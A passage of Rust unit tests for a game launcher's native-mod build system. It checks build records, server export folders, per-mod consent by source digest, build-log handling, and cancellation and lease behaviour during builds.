            Profile::Optimized,
            Target::Client,
            BuildOptions::default(),
            &|_| panic!("invalid records must not start a build"),
        )
        .map_err(String::from) else {
            panic!("invalid build must be refused");
        };
        assert!(error.contains("native-mods.json record"), "{error}");
        assert!(error.contains("Rebuild it"), "{error}");
    }

    /// A record (`native-mods.json`) must name its target ([`about`]).
    #[test]
    fn a_builds_record_requires_a_valid_target() {
        let d = dir("about-target");
        let record = |target: Option<&str>| {
            let json = match target {
                Some(target) => {
                    format!(r#"{{"base":"v2026.10.13","horizon":"{A}","target":"{target}"}}"#)
                }
                None => format!(r#"{{"base":"v2026.10.13","horizon":"{A}"}}"#),
            };
            fs::write(d.join("native-mods.json"), json).unwrap();
            about_in(&d)
        };
        assert_eq!(record(None), None);
        assert_eq!(record(Some("client")).unwrap().target, Target::Client);
        assert_eq!(record(Some("server")).unwrap().target, Target::Server);
        assert_eq!(record(Some("anything-else")), None);
        assert_eq!(record(Some("client")).unwrap().horizon, A);
    }

    /// The export ([`build_server`]): a standalone runtime folder with the engine, resources
    /// and the build's record, engine still executable, and nothing of the player's
    /// overwritten.
    #[test]
    fn an_exported_server_folder_keeps_its_files_and_overwrites_nothing() {
        let built = dir("export-built");
        fs::write(built.join(Target::Server.binary()), b"engine").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(
                built.join(Target::Server.binary()),
                std::fs::Permissions::from_mode(0o755),
            )
            .unwrap();
        }
        fs::create_dir_all(built.join("resources/data/bake")).unwrap();
        fs::write(built.join("resources/data/bake/table.json"), b"{}").unwrap();
        fs::create_dir_all(built.join("resources")).unwrap();
        fs::write(built.join("resources/lang.json"), b"{}").unwrap();
        let out = dir("export-out");
        let output = out.join("server");
        export(&built, &output).unwrap();
        assert_eq!(
            fs::read(output.join(Target::Server.binary())).unwrap(),
            b"engine"
        );
        assert_eq!(
            fs::read(output.join("resources/data/bake/table.json")).unwrap(),
            b"{}"
        );
        assert_eq!(fs::read(output.join("resources/lang.json")).unwrap(), b"{}");
        assert_eq!(
            fs::read_dir(&out).unwrap().flatten().count(),
            1,
            "no staging folder left beside it"
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(output.join(Target::Server.binary()))
                .unwrap()
                .permissions()
                .mode();
            assert_eq!(mode & 0o111, 0o111, "the engine stays executable");
        }
        // A folder already there is refused, and its contents are left alone.
        let taken = dir("export-taken");
        fs::write(taken.join("keep.txt"), b"mine").unwrap();
        let err = export(&built, &taken).unwrap_err();
        assert!(err.contains("already exists"), "{err}");
        assert_eq!(fs::read(taken.join("keep.txt")).unwrap(), b"mine");
        let failed = out.join("failed");
        assert!(export(&out.join("missing-source"), &failed).is_err());
        assert!(!failed.exists());
        assert_eq!(fs::read_dir(&out).unwrap().flatten().count(), 1);
    }

    #[test]
    fn server_install_is_not_playable_and_export_survives_cache_removal() {
        if std::env::var_os("HORIZON_SERVER_EXPORT_TEST_CHILD").as_deref()
            != Some(std::ffi::OsStr::new("1"))
        {
            // Environment overrides belong to this exact-test process only;
            // unrelated libtest threads must never see a temporary cache root.
            let home = tempfile::tempdir().unwrap();
            let temporary = home.path().join("tmp");
            fs::create_dir(&temporary).unwrap();
            let mut command = Command::new(std::env::current_exe().unwrap());
            command
                .args([
                    "--include-ignored",
                    "--exact",
                    "native_mods::tests::server_install_is_not_playable_and_export_survives_cache_removal",
                    "--nocapture",
                ])
                .env("HORIZON_SERVER_EXPORT_TEST_CHILD", "1")
                .env("HORIZON_LAUNCHER_NO_SELF_UPDATE", "1")
                .env("HORIZON_NO_AUDIO", "1")
                .env("RUST_BACKTRACE", "0")
                .env("TMPDIR", &temporary)
                .env("TMP", &temporary)
                .env("TEMP", &temporary)
                .stdin(Stdio::null())
                .stdout(Stdio::piped())
                .stderr(Stdio::piped());
            for (variable, directory) in [
                ("HORIZON_LAUNCHER_HOME", "launcher"),
                ("HORIZON_HOME", "home"),
                ("XDG_DATA_HOME", "data"),
                ("XDG_CONFIG_HOME", "config"),
                ("XDG_CACHE_HOME", "cache"),
                ("HORIZON_LAUNCHER_TRASH", "trash"),
                ("HORIZON_LAUNCHER_CLIPBOARD", "clipboard"),
                ("HORIZON_LAUNCHER_DESKTOP", "desktop"),
            ] {
                command.env(variable, home.path().join(directory));
            }
            // wait_with_output consumes the child, waits and closes its pipes
            // before any removal of the private home. Never replay raw stderr.
            let output = command
                .spawn()
                .expect("operation=spawn path_class=test_binary")
                .wait_with_output()
                .expect("operation=wait path_class=test_binary");
            let stderr = String::from_utf8_lossy(&output.stderr);
            let step = stderr
                .lines()
                .filter_map(|line| line.strip_prefix("NATIVE_SERVER_EXPORT_STEP="))
                .rfind(|step| {
                    [
                        "prepare_base",
                        "prepare_package",
                        "install",
                        "discoverability",
                        "export",
                        "remove_cache",
                        "verify_export",
                        "remove_project",
                        "verify_package",
                        "load_runtime",
                        "verify_runtime",
                        "cleanup",
                    ]
                    .contains(step)
                })
                .unwrap_or("not_started");
            let diagnostic = [
                ("install", "NATIVE_SERVER_EXPORT_INSTALL_OS="),
                ("remove", "NATIVE_SERVER_EXPORT_REMOVE_OS="),
            ]
            .into_iter()
            .find_map(|(operation, prefix)| {
                stderr.lines().find_map(|line| {
                    line.strip_prefix(prefix)?
                        .parse::<i32>()
                        .ok()
                        .map(|code| (operation, code))
                })
            })
            .unwrap_or(("isolated_test", 0));
            let assertion = stderr.lines().any(|line| {
                line.starts_with("assertion failed:") || line.starts_with("assertion `")
            });
            let error_class = match diagnostic.0 {
                "install" => "install_error",
                "remove" => "remove_error",
                _ if assertion => "assertion",
                _ => "other",
            };
            let completion = b"NATIVE_SERVER_EXPORT_COMPLETE";
            let completed = output
                .stdout
                .windows(completion.len())
                .filter(|window| *window == completion)
                .count()
                == 1;
            let status = output.status;
            assert!(
                status.success() && completed,
                "step={step} exit_status={status} completed={completed} error_class={error_class} operation={} path_class=server_cache os_error={}",
                diagnostic.0,
                diagnostic.1
            );
            drop(stderr);
            drop(output);
            home.close().unwrap_or_else(|error| {
                panic!(
                    "step=remove_private_home exit_status={status} error_class=remove_error operation=remove path_class=private_home os_error={:?}",
                    error.raw_os_error()
                )
            });
            return;
        }
        eprintln!("NATIVE_SERVER_EXPORT_STEP=prepare_base");
        let base = "native-test-server-base";
        let version = "native-test-server-cache";
        let source = backend::version_dir(base);
        fs::create_dir_all(source.join(".local/horizon-client/26.3")).unwrap();
        fs::write(
            source.join(".local/horizon-client/26.3/facts.json"),
            b"facts",
        )
        .unwrap();
        fs::write(source.join(Target::Server.binary()), b"unmodded").unwrap();
        let native_dir = horizon_platform::mod_package::mod_list::NATIVE_DIR;
        fs::create_dir_all(source.join(native_dir).join("stale")).unwrap();
        eprintln!("NATIVE_SERVER_EXPORT_STEP=prepare_package");
        let project = dir("server-runtime-project");
        write_bundle(&project, "exported", "pub fn hook() {}");
        for (path, bytes) in [
            ("assets/exported/probe.txt", "asset"),
            ("data/exported/native/probe.json", "{}"),
            ("jars/cache.jar", "not a project file"),
        ] {
            let path = project.join(path);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, bytes).unwrap();
        }
        let bundle = bundle_in(&project).unwrap().unwrap();
        let binary = dir("server-install").join("built");
        fs::write(&binary, b"modded").unwrap();
        eprintln!("NATIVE_SERVER_EXPORT_STEP=install");
        install(
            base,
            version,
            Target::Server,
            &binary,
            &[],
            &serde_json::json!({"target":"server"}),
            &[bundle],
            &|_| {},
        )
        .unwrap_or_else(|error| {
            // install's public error is a String. Recover only the numeric std
            // I/O suffix, never its arbitrary message or filesystem paths.
            let code = error
                .rsplit_once("(os error ")
                .and_then(|(_, tail)| tail.strip_suffix(')'))
                .and_then(|number| number.parse::<i32>().ok())
                .unwrap_or(0);
            panic!("NATIVE_SERVER_EXPORT_INSTALL_OS={code}")
        });
        eprintln!("NATIVE_SERVER_EXPORT_STEP=discoverability");
        assert!(!backend::installed().contains(&version.to_string()));
        let cached = Target::Server.directory(version);
        let output = dir("server-independent").join("export");
        eprintln!("NATIVE_SERVER_EXPORT_STEP=export");
        export(&cached, &output).unwrap();
        // install/export retain no files, iterators or compiler/tool children;
        // their synchronous calls have returned before this cache deletion.
        eprintln!("NATIVE_SERVER_EXPORT_STEP=remove_cache");
        fs::remove_dir_all(cached).unwrap_or_else(|error| {
            panic!(
                "NATIVE_SERVER_EXPORT_REMOVE_OS={}",
                error.raw_os_error().unwrap_or(0)
            )
        });
        eprintln!("NATIVE_SERVER_EXPORT_STEP=verify_export");
        assert_eq!(
            fs::read(output.join(Target::Server.binary())).unwrap(),
            b"modded"
        );
        assert_eq!(
            fs::read(output.join(".local/horizon-client/26.3/facts.json")).unwrap(),
            b"facts"
        );
        assert!(output.join("native-mods.json").is_file());
        eprintln!("NATIVE_SERVER_EXPORT_STEP=remove_project");
        fs::remove_dir_all(project).unwrap_or_else(|error| {
            panic!(
                "NATIVE_SERVER_EXPORT_REMOVE_OS={}",
                error.raw_os_error().unwrap_or(0)
            )
        });
        eprintln!("NATIVE_SERVER_EXPORT_STEP=verify_package");
        let package = output.join(native_dir).join("exported");
        assert_eq!(
            fs::read(package.join("assets/exported/probe.txt")).unwrap(),
            b"asset"
        );
        assert_eq!(
            fs::read(package.join("data/exported/native/probe.json")).unwrap(),
            b"{}"
        );
        assert!(!package.join("jars").exists());
        assert!(!output.join(native_dir).join("stale").exists());
        eprintln!("NATIVE_SERVER_EXPORT_STEP=load_runtime");
        let runtime = horizon_platform::mod_package::runtime::Runtime::load(
            &output.join(Target::Server.binary()),
            &[mod_vocab::__private::native::BuiltMod {
                id: "exported",
                version: "0.1.0",
                side: mod_vocab::Side::Client,
            }],
        )
        .unwrap();
        eprintln!("NATIVE_SERVER_EXPORT_STEP=verify_runtime");
        assert_eq!(runtime.packages()[0].path, package);
        eprintln!("NATIVE_SERVER_EXPORT_STEP=cleanup");
        drop(runtime);
        let _ = fs::remove_dir_all(source);
        println!("NATIVE_SERVER_EXPORT_COMPLETE");
    }

    /// The export's own gate: an output that already exists is refused before anything is
    /// downloaded or compiled (a base that isn't installed would refuse the build otherwise),
    /// and no instance is edited or version selected.
    #[test]
    fn a_server_build_refuses_an_existing_output_before_building() {
        let _guard = scratch_state();
        backend::Settings::load().allow_native_mods().unwrap();
        let output = dir("server-output");
        let folder = dir("server-mods");
        write_bundle(&folder, "hello", "fn hook() {}");
        let instances_before = instances::list();
        let selected_before = backend::Settings::load().selected;
        let err = build_server(
            "v0.0.0-not-installed",
            &folder,
            &output,
            Some(Profile::Optimized),
            ServerExport::default(),
            |_| {},
            |_| false,
        )
        .unwrap_err();
        let err = String::from(err);
        assert!(err.contains("already exists"), "{err}");
        assert!(fs::read_to_string(log_path()).unwrap().contains(&err));
        let managed = root().join("forbidden-export");
        let err = build_server(
            "v0.0.0-not-installed",
            &folder,
            &managed,
            Some(Profile::Optimized),
            ServerExport::default(),
            |_| {},
            |_| false,
        )
        .unwrap_err();
        let err = String::from(err);
        assert!(
            err.contains("outside the launcher's managed folders"),
            "{err}"
        );
        assert!(!managed.exists());
        assert_eq!(instances::list(), instances_before, "no instance is edited");
        assert_eq!(
            backend::Settings::load().selected,
            selected_before,
            "no version is selected"
        );
    }

    #[test]
    fn automatic_build_does_not_save_its_effective_profile() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let file = backend::data_dir().join("instances.json");
        let previous = fs::read(&file).ok();
        let stored = br#"{"instances":{"horizon":{"native_profile":"balanced"}}}"#;
        fs::write(&file, stored).unwrap();
        let instance = instances::find("horizon").unwrap();
        let folder = dir("automatic-profile");
        let error = build(
            "v2099.09.09",
            &folder,
            &instance,
            None,
            Asked {
                caller: Caller::CommandLine,
                back_up: BackUp::Ask,
                diagnostics: Diagnostics::default(),
            },
            |_| {},
            |_| false,
        )
        .unwrap_err();
        assert!(String::from(error).contains("is not prepared yet"));
        assert_eq!(fs::read(&file).unwrap(), stored);
        if let Some(previous) = previous {
            fs::write(file, previous).unwrap();
        } else {
            fs::remove_file(file).unwrap();
        }
        fs::remove_dir_all(folder).unwrap();
        original.save().unwrap();
    }

    #[test]
    fn folder_planning_reuses_the_build_snapshot_without_restaging_packages() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let folder = dir("profile-snapshot");
        write_bundle(&folder, "snapshot", "");
        fs::write(
            folder.join("Cargo.toml"),
            "[package]\nname='snapshot'\nversion='0.1.0'\n[dependencies]\nhorizon-client='0.1'\n",
        )
        .unwrap();
        let preview = root().join(planning::CHECKED);
        fs::create_dir_all(&preview).unwrap();
        let sentinel = preview.join("snapshot-sentinel");
        fs::write(&sentinel, b"retained").unwrap();
        let plan = planning::classify(&folder, None).unwrap();
        assert_eq!(plan.mods.len(), 1);
        assert_eq!(plan.mods[0].0, "snapshot");
        assert!(
            matches!(&plan.mods[0].1, Route::Invalid { reason } if reason.contains("E_GAME_DEPENDENCY"))
        );
        assert_eq!(fs::read(&sentinel).unwrap(), b"retained");
        fs::remove_file(sentinel).unwrap();
        fs::remove_dir_all(folder).unwrap();
        original.save().unwrap();
    }

    #[test]
    fn missing_consent_blocks_all_build_routes_before_http_or_staging() {
        use std::net::TcpListener;
        let _guard = scratch_state();
        let original = backend::Settings::load();
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        fs::create_dir_all(backend::data_dir()).unwrap();
        fs::write(backend::data_dir().join("settings.json"), serde_json::json!({"native_warning": true, "proxy": format!("http://{}", listener.local_addr().unwrap())}).to_string()).unwrap();
        let folder = dir("consent-missing");
        let output = folder.join("export");
        let log_before = fs::read(log_path()).ok();
        fn denied<T>(result: Result<T, Failed>) {
            assert!(matches!(result, Err(Failed::NoConsent)));
        }
        let profile = Profile::Optimized;
        let base = "uninstalled";
        denied(build_server(
            base,
            &folder,
            &output,
            Some(profile),
            ServerExport::default(),
            |_| {},
            |_| false,
        ));
        for choice in [Some(profile), None] {
            denied(build(
                base,
                &folder,
                &instances::selected(),
                choice,
                Asked {
                    caller: Caller::CommandLine,
                    back_up: BackUp::Ask,
                    diagnostics: Diagnostics::default(),
                },
                |_| {},
                |_| false,
            ));
        }
        denied(sync_internals(&folder));
        let expected = require_consent().unwrap_err().to_string();
        assert_eq!(
            pinned_catalog_with_modules(&folder).err().unwrap(),
            expected
        );
        let preview = root().join(planning::CHECKED);
        fs::create_dir_all(&preview).unwrap();
        let marker = preview.join("permission-sentinel");
        fs::write(&marker, b"unchanged").unwrap();
        denied(routes(&folder, None));
        assert_eq!(
            fs::read(&marker).unwrap(),
            b"unchanged",
            "preview never stages before consent"
        );
        fs::remove_file(marker).unwrap();
        assert!(
            matches!(listener.accept(), Err(error) if error.kind() == std::io::ErrorKind::WouldBlock),
            "zero HTTP requests"
        );
        assert!(!output.exists());
        assert_eq!(
            fs::read(log_path()).ok(),
            log_before,
            "no build staging or log writes"
        );
        backend::Settings::load().allow_native_mods().unwrap();
        assert!(backend::Settings::load().native_mods_allowed_at.is_some());
        require_consent().unwrap();
        original.save().unwrap();
    }

    /// Install consent and individual digests cannot approve a different group,
    /// a different operation or a changed source at the same version.
    #[test]
    fn per_mod_consent_names_a_new_or_changed_native_mod() {
        if !in_own_home("native_mods::tests::per_mod_consent_names_a_new_or_changed_native_mod") {
            return;
        }
        let _guard = scratch_state();
        let original = backend::Settings::load();
        let mut cleared = backend::Settings::load();
        cleared.native_mod_consents.remove("hello");
        cleared.native_consents_migrated = true;
        cleared.save().unwrap();
        cleared.allow_native_mods().unwrap();
        let folder = dir("consent-per-mod");
        write_bundle(&folder, "hello", "fn hook() {}");
        let bundle = scan_bundles(&folder).unwrap().pop().unwrap();
        let digest = source_digest(&bundle).expect("the bundle's files read");
        let mods = vec![(bundle.manifest.id.clone(), Some(digest.clone()))];
        // Only the legacy global grant stands: `hello` is refused, by name.
        let refused = |mods: &[(String, Option<String>)]| {
            let error = check_mod_consents(&folder, Target::Client, false, mods).unwrap_err();
            assert!(
                matches!(&error, Failed::Unconsented(ids) if ids == &["hello".to_string()]),
                "{error:?}"
            );
            assert!(error.to_string().contains("hello"), "{error}");
        };
        refused(&mods);
        // Simulate the older launcher's per-package consent.
        backend::Settings::load()
            .record_native_mod_consents(&[("hello".into(), digest)])
            .unwrap();
        // A raw digest from a previous launcher cannot authorize an unrestricted build.
        refused(&mods);
        trust_native_code();
        check_mod_consents(&folder, Target::Client, false, &mods).unwrap();
        check_mod_consents(&folder, Target::Client, false, &mods).unwrap();
        assert!(check_mod_consents(&folder, Target::Server, false, &mods).is_err());
        assert!(check_mod_consents(&folder, Target::Client, true, &mods).is_err());
        assert!(check_mod_consents(&folder.join("other"), Target::Client, false, &mods).is_err());
        let mut group = mods.clone();
        group.push(("dependency".into(), Some("1".repeat(64))));
        backend::Settings::load()
            .record_native_mod_consents(&[("dependency".into(), "1".repeat(64))])
            .unwrap();
        assert!(check_mod_consents(&folder, Target::Client, false, &group).is_err());
        // The same mod with changed files is a mod never consented to, again.
        refused(&[("hello".to_string(), Some("0".repeat(64)))]);
        trust_native_code();
        check_mod_consents(&folder, Target::Client, false, &group).unwrap();
        group.reverse();
        check_mod_consents(&folder, Target::Client, false, &group).unwrap();
        group.reverse();
        refused(&mods);
        group[1].1 = Some("2".repeat(64));
        assert!(check_mod_consents(&folder, Target::Client, false, &group).is_err());
        trust_native_code();
        assert!(
            check_mod_consents(&folder, Target::Client, true, &[("hello".into(), None)]).is_err()
        );
        assert!(check_mod_consents(&folder, Target::Client, true, &mods).is_err());
        // The CLI flag never restores a switch revoked while a build waits.
        trust_native_code();
        backend::Settings::load().revoke_native_mods().unwrap();
        assert!(matches!(
            check_mod_consents(&folder, Target::Client, true, &mods),
            Err(Failed::NoConsent)
        ));
        assert!(backend::Settings::load().native_mods_allowed_at.is_none());
        original.save().unwrap();
        let _ = fs::remove_dir_all(&folder);
    }

    /// `--trust-native-code` keeps what the window's approval keeps: an installed build's group,
    /// and each of its mods, which is what a new pack turns one on by.
    #[test]
    fn approving_an_installed_build_from_the_command_line_records_its_mods() {
        if !in_own_home(
            "native_mods::tests::approving_an_installed_build_from_the_command_line_records_its_mods",
        ) {
            return;
        }
        backend::Settings::load().allow_native_mods().unwrap();
        let home = tempfile::tempdir().unwrap();
        let mods = ["gems", "maps"].map(|id| (id.to_owned(), Some(id.repeat(16))));
        let recorded = |mods: &[(String, Option<String>)]| {
            let settings = backend::Settings::load();
            mods.iter()
                .filter(|(id, d)| settings.native_mod_consented(id, d.as_ref().unwrap()))
                .count()
        };
        let trusted = |target, external, mods: &[_]| {
            trust_native_code();
            check_mod_consents(home.path(), target, external, mods).unwrap();
        };
        // A chosen folder and a server build say nothing about the installed mods.
        trusted(Target::Client, true, &mods);
        trusted(Target::Server, false, &mods);
        assert_eq!(recorded(&mods), 0);
        trusted(Target::Client, false, &mods);
        assert_eq!(recorded(&mods), 2);
        // A group an older launcher approved gets its mods' records with the next approval, not
        // from a build that asks nothing.
        let older = [("hud".to_owned(), Some("a".repeat(64)))];
        let grant = installed_build_grant(home.path(), &older).unwrap();
        let mut settings = backend::Settings::load();
        settings.record_native_mod_consents(&[grant]).unwrap();
        check_mod_consents(home.path(), Target::Client, false, &older).unwrap();
        assert_eq!(recorded(&older), 0);
        trusted(Target::Client, false, &older);
        assert_eq!(recorded(&older), 1);
        // One mod's record alone permits no build of another group.
        assert!(check_mod_consents(home.path(), Target::Client, false, &mods[..1]).is_err());
    }

    /// The build log ([`clear_log`], [`append_log`]): fresh for every attempt, and an early
    /// failure (before any command ran) recorded in it, in one test because they share the
    /// one log file.
    #[test]
    fn the_log_is_fresh_per_attempt_and_keeps_early_failures() {
        let _guard = scratch_state();
        backend::Settings::load().allow_native_mods().unwrap();
        clear_log().unwrap();
        append_log("the last build's output").unwrap();
        clear_log().unwrap();
        assert_eq!(fs::read(log_path()).unwrap(), b"");
        append_log("a line").unwrap();
        append_log("another").unwrap();
        assert_eq!(fs::read_to_string(log_path()).unwrap(), "a line\nanother\n");
        // A build that fails before anything runs empties the old log and says why.
        let folder = dir("log-early");
        write_bundle(&folder, "hello", "fn hook() {}");
        let out = dir("log-early-out");
        let err = build_server(
            "v0.0.0-not-installed",
            &folder,
            &out.join("server"),
            Some(Profile::Optimized),
            ServerExport::default(),
            |_| {},
            |_| false,
        )
        .unwrap_err();
        let err = String::from(err);
        assert!(err.contains("is not prepared yet"), "{err}");
        let log = fs::read_to_string(log_path()).unwrap();
        assert!(log.contains("is not prepared yet"), "{log}");
        // The command line's log names the command that prepares it (#18659).
        assert!(log.contains("`horizon-launcher prepare --version"), "{log}");
        assert!(!log.contains("Build again"), "{log}");
        assert!(!log.contains("the last build's output"), "{log}");
        // A failure after compiler output keeps those diagnostics and the final reason.
        let failure: Result<(), String> = logged(String::clone, &|_| {}, |_| {
            append_log("error[E0425]: cannot find value `missing` in this scope")?;
            Err("Could not export the engine".into())
        });
        assert!(failure.is_err());
        let log = fs::read_to_string(log_path()).unwrap();
        assert!(log.starts_with("error[E0425]"), "{log}");
        assert_result_then_cleanup(&log, "The build failed: Could not export the engine");
        assert!(!log.contains("Build completed."), "{log}");
        let success: Result<(), String> = logged(String::clone, &|_| {}, |_| Ok(()));
        success.unwrap();
        let log = fs::read_to_string(log_path()).unwrap();
        assert_result_then_cleanup(&log, "Build completed.");
        assert!(!log.contains("error[E0425]"), "{log}");
        assert!(!log.contains("The build failed:"), "{log}");
    }

    /// #18469: a build attempt from the window while another build or its cleanup holds the
    /// lease leaves that build's log, result included, as it is.
    #[test]
    fn a_busy_attempt_leaves_the_running_builds_log_alone() {
        let _guard = scratch_state();
        clear_log().unwrap();
        append_log("Build completed.").unwrap();
        let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
        assert_eq!(begin_log(), Ok(false));
        assert_eq!(
            fs::read_to_string(log_path()).unwrap(),
            "Build completed.\n"
        );
        drop(lease);
        assert_eq!(begin_log(), Ok(true));
        assert_eq!(fs::read(log_path()).unwrap(), b"");
    }

    /// #18669: the window gets the result while the build still holds its lease, and only then
    /// does the old-build cleanup run; what the caller gets back waits for the cleanup.
    #[test]
    fn the_result_is_handed_on_before_the_cleanup() {
        let _guard = scratch_state();
        for outcome in [Ok(7), Err("Could not export the engine".to_string())] {
            let order = std::cell::RefCell::new(Vec::new());
            let returned = logged_then(
                String::clone,
                crate::native_cache::Cache::acquire(&backend::build_dir()).map_err(cache_error),
                |_| outcome.clone(),
                |result| {
                    order.borrow_mut().push("result");
                    // The lease is still held: a new attempt is refused as busy.
                    assert_eq!(begin_log(), Ok(false));
                    result
                },
                |_| order.borrow_mut().push("cleanup"),
            );
            assert_eq!(returned, outcome);
            assert_eq!(*order.borrow(), ["result", "cleanup"]);
            let log = fs::read_to_string(log_path()).unwrap();
            let line = match &outcome {
                Ok(_) => "Build completed.".to_string(),
                Err(error) => format!("The build failed: {error}"),
            };
            assert_eq!(log.lines().last(), Some(line.as_str()), "{log}");
        }
    }

    /// #18669: a build started while this launcher's last build still cleans up says so and
    /// waits, rather than being refused as busy; Stop ends the wait.
    #[test]
    fn a_build_waits_for_the_last_cleanup_and_stop_ends_the_wait() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let cleaning = BUILD_TURN
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let steps = std::cell::RefCell::new(Vec::new());
        let result = build_then(
            "v0.0.0-not-installed",
            || Ok(dir("waits")),
            false,
            &instances::selected(),
            None,
            Asked {
                caller: Caller::Window,
                back_up: BackUp::Ask,
                diagnostics: Diagnostics::default(),
            },
            |step| {
                if matches!(step, Step::Waiting) {
                    cancel();
                }
                steps.borrow_mut().push(step.label());
            },
            |_| false,
            None,
            |result| result,
        );
        drop(cleaning);
        CANCEL.store(false, Ordering::Relaxed);
        original.save().unwrap();
        assert!(
            matches!(&result, Err(Failed::Other(error)) if error == CANCELLED),
            "{:?}",
            result.map_err(String::from)
        );
        assert_eq!(*steps.borrow(), [Step::Waiting.label()]);
    }

    /// #19300: a Stop pressed after the window started a build but before its worker ran ends
    /// that build before any step, rather than being cleared by it.
    #[test]
    fn a_stop_pressed_before_the_worker_runs_ends_the_build() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        arm_cancel();
        cancel();
        let steps = std::cell::RefCell::new(Vec::new());
        let result = build_then(
            "v0.0.0-not-installed",
            || -> Result<PathBuf, String> { panic!("staged after Stop") },
            false,
            &instances::selected(),
            None,
            Asked {
                caller: Caller::Window,
                back_up: BackUp::Ask,
                diagnostics: Diagnostics::default(),
            },
            |step| steps.borrow_mut().push(step.label()),
            |_| false,
            None,
            |result| result,
        );
        arm_cancel();
        original.save().unwrap();
        assert!(
            matches!(&result, Err(Failed::Other(error)) if error == CANCELLED),
            "{:?}",
            result.map_err(String::from)
        );
        assert!(steps.borrow().is_empty(), "{:?}", steps.borrow());
    }

    /// #19300: an SDK index request that failed while Stop was pending ends as the stop.
    #[test]
    fn a_failed_index_request_while_stopping_ends_as_the_stop() {
        let _guard = scratch_state();
        let offline = || sdk_cache::Refusal::Offline {
            build: "the Nov 13 update".into(),
            bytes: None,
        };
        arm_cancel();
        assert_ne!(refused_unless_stopped(offline()), CANCELLED);
        cancel();
        let stopped = refused_unless_stopped(offline());
        arm_cancel();
        assert_eq!(stopped, CANCELLED);
    }

    /// #18669: native mods turned off in Storage while a build waits for the last cleanup stop
    /// that build once it takes its turn, before any build step.
    #[test]
    fn a_waiting_build_checks_consent_again_once_it_takes_its_turn() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let (release, released) = std::sync::mpsc::channel::<()>();
        let (held, holding) = std::sync::mpsc::channel();
        // The last build's cleanup, holding the turn until it is told to end.
        let cleanup = std::thread::spawn(move || {
            let _turn = BUILD_TURN
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            held.send(()).unwrap();
            let _ = released.recv();
        });
        holding.recv().unwrap();
        let steps = std::cell::RefCell::new(Vec::new());
        let result = build_then(
            "v0.0.0-not-installed",
            || -> Result<PathBuf, String> { panic!("staged without consent") },
            false,
            &instances::selected(),
            None,
            Asked {
                caller: Caller::Window,
                back_up: BackUp::Ask,
                diagnostics: Diagnostics::default(),
            },
            |step| {
                if matches!(step, Step::Waiting) {
                    let mut settings = backend::Settings::load();
                    settings.native_mods_allowed_at = None;
                    settings.save().unwrap();
                    release.send(()).unwrap();
                }
                steps.borrow_mut().push(step.label());
            },
            |_| false,
            None,
            |result| result,
        );
        cleanup.join().unwrap();
        original.save().unwrap();
        assert!(
            matches!(result, Err(Failed::NoConsent)),
            "{:?}",
            result.map_err(String::from)
        );
        assert_eq!(*steps.borrow(), [Step::Waiting.label()]);
    }

    /// #18669 with #18659: a window build that waited for its base's Prepare then waits for the
    /// last build's cleanup, and builds the instance and base its request captured.
    #[test]
    fn a_build_that_waited_for_prepare_waits_for_the_cleanup_then_builds_what_it_captured() {
        use prepare_first::{Next, Now, Snapshot, Waiting};
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let instance = instances::selected();
        let base = "v0.0.0-captured-base";
        let waiting = Waiting {
            snapshot: Snapshot::of(&instance, None, base.into(), BackUp::Ask, true),
            needs: base.into(),
            started: true,
        };
        let now = |preparing, ended| Now {
            snapshot: Some(waiting.snapshot.clone()),
            preparing,
            installing: None,
            ended,
        };
        let unprepared = |tag: &str| Err(backend::NotReady::Unprepared(tag.into()));
        assert_eq!(
            prepare_first::next(&waiting, &now(true, None), unprepared),
            Next::Wait
        );
        assert_eq!(
            prepare_first::next(&waiting, &now(false, Some((base, None))), |_| Ok(())),
            Next::Build
        );
        // Prepare ended, but the last build still cleans up: the worker waits for its turn.
        let (release, released) = std::sync::mpsc::channel::<()>();
        let (held, holding) = std::sync::mpsc::channel();
        let cleanup = std::thread::spawn(move || {
            let _turn = BUILD_TURN
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            held.send(()).unwrap();
            let _ = released.recv();
        });
        holding.recv().unwrap();
        let folder = dir("waited-for-prepare");
        write_bundle(&folder, "hello", "fn hook() {}");
        let steps = std::cell::RefCell::new(Vec::new());
        let result = build_then(
            &waiting.snapshot.base,
            // The shared staging folder is written only once this build has its turn.
            || {
                steps.borrow_mut().push("staged".to_string());
                Ok(folder.clone())
            },
            false,
            &instance,
            None,
            Asked {
                caller: Caller::Window,
                back_up: waiting.snapshot.back_up.clone(),
                diagnostics: Diagnostics::default(),
            },
            |step| {
                if matches!(step, Step::Waiting) {
                    release.send(()).unwrap();
                }
                steps.borrow_mut().push(step.label());
            },
            |_| false,
            None,
            |result| result,
        );
        cleanup.join().unwrap();
        original.save().unwrap();
        assert_eq!(
            steps.borrow().get(..2),
            Some(&[Step::Waiting.label(), "staged".to_string()][..])
        );
        // It went on to build the captured base, which isn't installed here: the build names it.
        let error = String::from(result.unwrap_err());
        assert!(error.contains(base), "{error}");
    }

    /// #19294: the Mods tab's route check needs no build lease, so one running beside a build
    /// can't make that build wait or fail.
    #[test]
    fn a_route_check_runs_beside_a_build_without_its_lease() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let home = dir("routes-beside-build");
        let build = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
        let checked = routes(&home, None).map_err(String::from);
        drop(build);
        original.save().unwrap();
        let _ = fs::remove_dir_all(home);
        // It read the instance's mods, which a check refused for the build's lease never does.
        let error = checked.unwrap_err();
